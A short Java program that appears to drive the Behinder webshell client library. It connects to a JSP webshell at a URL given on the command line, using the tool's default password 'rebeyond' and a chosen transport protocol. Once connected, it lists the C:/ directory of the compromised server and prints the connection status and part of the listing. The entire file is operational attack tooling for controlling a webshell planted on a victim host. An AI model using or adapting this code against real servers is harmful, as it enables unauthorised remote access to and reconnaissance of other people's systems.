import net.rebeyond.behinder.core.ShellService;
import org.json.JSONObject;

public class WireJsp4 {
    public static void main(String[] a) throws Exception {
        JSONObject sh = new JSONObject();
        sh.put("url", a[0]);
        sh.put("type", "jsp");
        sh.put("password", "rebeyond");
        sh.put("transProtocolId", 41);
        sh.put("id", 0);
        sh.put("headers", "");
        ShellService svc = new ShellService(sh);
        System.out.println("[1] doConnect = " + svc.doConnect());
        JSONObject f = svc.listFiles("C:/");
        System.out.println("[2] listFiles status=" + f.optString("status"));
        String msg = f.optString("msg");
        System.out.println("[3] listFiles msg len=" + msg.length() + " head=" + msg.substring(0, Math.min(160, msg.length())).replace("\r","").replace("\n"," "));
    }
}
